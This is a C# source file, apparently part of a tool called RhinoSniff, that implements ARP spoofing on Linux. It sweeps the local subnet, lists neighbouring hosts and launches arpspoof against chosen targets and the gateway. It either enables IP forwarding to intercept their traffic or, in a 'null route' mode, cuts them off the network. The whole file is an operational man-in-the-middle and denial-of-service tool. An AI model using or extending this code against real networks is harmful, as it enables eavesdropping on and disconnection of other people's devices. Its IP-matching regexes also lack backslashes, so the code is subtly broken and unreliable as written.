using System.Diagnostics;
using System.Net;
using System.Net.NetworkInformation;
using System.Text.RegularExpressions;
using RhinoSniff.Core.Interfaces;
using RhinoSniff.Core.Models;
using RhinoSniff.Core.Services;

namespace RhinoSniff.Platform.Linux;

public sealed class LinuxArpSpoofProvider : IArpSpoofProvider
{
    private readonly List<Process> _procs = new();

    public bool IsRunning { get; private set; }
    public bool SupportsActiveSpoof => File.Exists("/usr/bin/arpspoof") || File.Exists("/usr/sbin/arpspoof");
    public string StatusMessage { get; private set; } = "Idle";
    public event Action<string>? StatusChanged;

    public async Task<ArpGatewayInfo> GetGatewayAsync(AdapterInfo adapter, CancellationToken ct = default)
    {
        var info = new ArpGatewayInfo
        {
            InterfaceName = adapter.Name,
            LocalIp = adapter.IpAddress,
            LocalMac = adapter.MacAddress,
            GatewayIp = adapter.Gateway
        };

        if (string.IsNullOrWhiteSpace(info.GatewayIp))
        {
            var (_, stdout, _) = await ProcessRunner.RunAsync("ip", $"route show default dev {adapter.Name}", ct).ConfigureAwait(false);
            var m = Regex.Match(stdout, @"default via (d+.d+.d+.d+)");
            if (!m.Success)
            {
                var (_, stdoutAll, _) = await ProcessRunner.RunAsync("ip", "route show default", ct).ConfigureAwait(false);
                m = Regex.Match(stdoutAll, @"default via (d+.d+.d+.d+)");
            }
            if (m.Success) info.GatewayIp = m.Groups[1].Value;
        }

        if (!string.IsNullOrWhiteSpace(info.GatewayIp))
        {
            var (_, neigh, _) = await ProcessRunner.RunAsync("ip", $"neigh show {info.GatewayIp}", ct).ConfigureAwait(false);
            var mm = Regex.Match(neigh, @"lladdr ([0-9a-fA-F:]{17})");
            if (mm.Success) info.GatewayMac = mm.Groups[1].Value.ToUpperInvariant();
        }

        return info;
    }

    public async Task<IReadOnlyList<ArpTarget>> ScanNeighborsAsync(AdapterInfo adapter, bool deepSweep, CancellationToken ct = default)
    {
        if (deepSweep && !string.IsNullOrWhiteSpace(adapter.IpAddress))
        {
            var parts = adapter.IpAddress.Split('.');
            if (parts.Length == 4)
            {
                var prefix = $"{parts[0]}.{parts[1]}.{parts[2]}";
                var sem = new SemaphoreSlim(32);
                var sweepTasks = Enumerable.Range(1, 254).Select(async i =>
                {
                    await sem.WaitAsync(ct).ConfigureAwait(false);
                    try
                    {
                        using var p = new Ping();
                        await p.SendPingAsync($"{prefix}.{i}", 250).ConfigureAwait(false);
                    }
                    catch { }
                    finally { sem.Release(); }
                });
                try { await Task.WhenAll(sweepTasks).ConfigureAwait(false); } catch { }
            }
        }

        var map = new Dictionary<string, ArpTarget>(StringComparer.OrdinalIgnoreCase);
        var (_, stdout, _) = await ProcessRunner.RunAsync("ip", $"neigh show dev {adapter.Name}", ct).ConfigureAwait(false);
        foreach (var line in stdout.Split('\n', StringSplitOptions.RemoveEmptyEntries))
        {
            var ipMatch = Regex.Match(line, @"^(d+.d+.d+.d+)");
            var macMatch = Regex.Match(line, @"lladdr ([0-9a-fA-F:]{17})");
            if (!ipMatch.Success || !macMatch.Success) continue;
            var ip = ipMatch.Groups[1].Value;
            var state = line.Trim().Split(' ').LastOrDefault() ?? "";
            map[ip] = new ArpTarget
            {
                Ip = ip,
                Mac = macMatch.Groups[1].Value.ToUpperInvariant(),
                State = state
            };
        }

        if (File.Exists("/proc/net/arp"))
        {
            foreach (var line in (await File.ReadAllLinesAsync("/proc/net/arp", ct).ConfigureAwait(false)).Skip(1))
            {
                var cols = line.Split(' ', StringSplitOptions.RemoveEmptyEntries);
                if (cols.Length >= 6 && cols[5] == adapter.Name && cols[3] != "00:00:00:00:00:00" && !map.ContainsKey(cols[0]))
                {
                    map[cols[0]] = new ArpTarget { Ip = cols[0], Mac = cols[3].ToUpperInvariant(), State = "ARP" };
                }
            }
        }

        return map.Values.OrderBy(t => Version.TryParse(t.Ip, out var v) ? v : new Version(0, 0, 0, 0)).ToList();
    }

    public Task<bool> StartAsync(AdapterInfo adapter, ArpGatewayInfo gateway, IReadOnlyList<ArpTarget> targets, bool nullRoute, CancellationToken ct = default)
    {
        Stop();
        if (string.IsNullOrWhiteSpace(gateway.GatewayIp) || targets.Count == 0)
        {
            SetStatus("Gateway IP and at least one target are required.");
            return Task.FromResult(false);
        }

        var exe = File.Exists("/usr/sbin/arpspoof") ? "/usr/sbin/arpspoof"
            : File.Exists("/usr/bin/arpspoof") ? "/usr/bin/arpspoof" : "arpspoof";

        if (!SupportsActiveSpoof)
        {
            SetStatus("arpspoof not installed (install dsniff package).");
            return Task.FromResult(false);
        }

        try
        {
            if (!nullRoute && File.Exists("/proc/sys/net/ipv4/ip_forward"))
            {
                try { File.WriteAllText("/proc/sys/net/ipv4/ip_forward", "1"); } catch { }
            }

            foreach (var t in targets)
            {
                var p = Process.Start(new ProcessStartInfo
                {
                    FileName = exe,
                    Arguments = $"-i {adapter.Name} -t {t.Ip} -r {gateway.GatewayIp}",
                    RedirectStandardError = true,
                    RedirectStandardOutput = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                });
                if (p != null)
                {
                    _procs.Add(p);
                    _ = Task.Run(async () =>
                    {
                        var err = await p.StandardError.ReadToEndAsync().ConfigureAwait(false);
                        if (p.ExitCode != 0 && !string.IsNullOrWhiteSpace(err))
                            SetStatus(err.Trim().Split('\n')[0]);
                    });
                }
            }

            IsRunning = _procs.Count > 0;
            SetStatus(IsRunning ? $"Running for {_procs.Count} target(s) on {adapter.Name}" : "Failed to start arpspoof (root required).");
            return Task.FromResult(IsRunning);
        }
        catch (Exception ex)
        {
            SetStatus($"ARP error: {ex.Message}");
            return Task.FromResult(false);
        }
    }

    public void Stop()
    {
        foreach (var p in _procs)
        {
            try { if (!p.HasExited) p.Kill(entireProcessTree: true); } catch { }
            try { p.Dispose(); } catch { }
        }
        _procs.Clear();
        IsRunning = false;
        SetStatus("Stopped");
    }

    private void SetStatus(string msg)
    {
        StatusMessage = msg;
        StatusChanged?.Invoke(msg);
    }

    public void Dispose() => Stop();
}
